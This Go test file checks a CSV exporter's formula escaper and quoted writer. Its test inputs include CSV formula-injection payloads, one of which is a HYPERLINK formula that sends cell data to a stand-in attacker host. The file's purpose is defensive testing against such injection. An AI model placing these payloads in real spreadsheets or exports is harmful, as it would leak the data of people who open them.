package exports

import (
	"encoding/csv"
	"slices"
	"strings"
	"testing"
)

func TestEscapeFormula(t *testing.T) {
	const source = "spec/services/data_exports/csv/formula_escaper_spec.rb (v1.57.0)"
	escaped := []string{
		"=1+1", "+1+1", "-1+SUM(A1)", "@SUM(1)", `=HYPERLINK("https://attacker.example/?c"&A1,"Open invoice")`,
		"\tcmd", "\rcmd", "\ncmd", "\t=1+1", "\n=HYPERLINK(\"https://attacker.example\")", "  @SUM(1)", " =1+1",
		"\x00=1+1", "＝1+1", "＋1", "－1", "＠SUM(1)", "-150\n", "--1",
	}
	kept := []string{"-150", "-1.5", "+42", "150", "0.5", "1-2", "foo=bar", "a@b.com", "customer name", "", " ", "2024-01-31", "100.0"}
	t.Logf("source: %s", source)
	for _, v := range escaped {
		if got := escapeFormula(v); got != "'"+v {
			t.Errorf("escapeFormula(%q): got = %q, want = %q", v, got, "'"+v)
		}
	}
	for _, v := range kept {
		if got := escapeFormula(v); got != v {
			t.Errorf("escapeFormula(%q): got = %q, want = %q", v, got, v)
		}
	}
	if plainNumber("+-5") || plainNumber("1.") || plainNumber(".5") || plainNumber("１") {
		t.Errorf("plainNumber: got = true for a malformed number, want = false")
	}
}

func TestCSVWriter(t *testing.T) {
	const source = "spec/services/data_exports/csv/quoted_writer_spec.rb (v1.57.0)"
	s := func(v string) *string { return &v }
	tests := []struct {
		name string
		rows [][]*string
		want string
	}{
		{name: "every value quoted, nil empty", rows: [][]*string{{s("name"), s(""), nil, s("42"), s("1.5"), s("true")}}, want: "\"name\",\"\",,\"42\",\"1.5\",\"true\"\n"},
		{name: "formulas escaped", rows: [][]*string{{s("=1+1"), s("-150")}}, want: "\"'=1+1\",\"-150\"\n"},
		{name: "one line per row", rows: [][]*string{{s("a")}, {nil, s("b")}}, want: "\"a\"\n,\"b\"\n"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Logf("source: %s", source)
			var w csvWriter
			for _, r := range tt.rows {
				w.Write(r)
			}
			if got := w.String(); got != tt.want {
				t.Errorf("got = %q, want = %q", got, tt.want)
			}
		})
	}
	t.Run("separators and quotes stay in one field", func(t *testing.T) {
		t.Logf("source: %s", source)
		var w csvWriter
		w.Write([]*string{s(`a","b`), s("safe;=1+1;safe"), s("multi\nline")})
		if !strings.HasPrefix(w.String(), `"a"",""b",`) {
			t.Errorf("got = %q, want = a prefix \"a\"\",\"\"b\",", w.String())
		}
		got, err := csv.NewReader(strings.NewReader(w.String())).Read()
		if want := []string{`a","b`, "safe;=1+1;safe", "multi\nline"}; err != nil || !slices.Equal(got, want) {
			t.Errorf("parsed: got = %q, %v, want = %q", got, err, want)
		}
	})
}
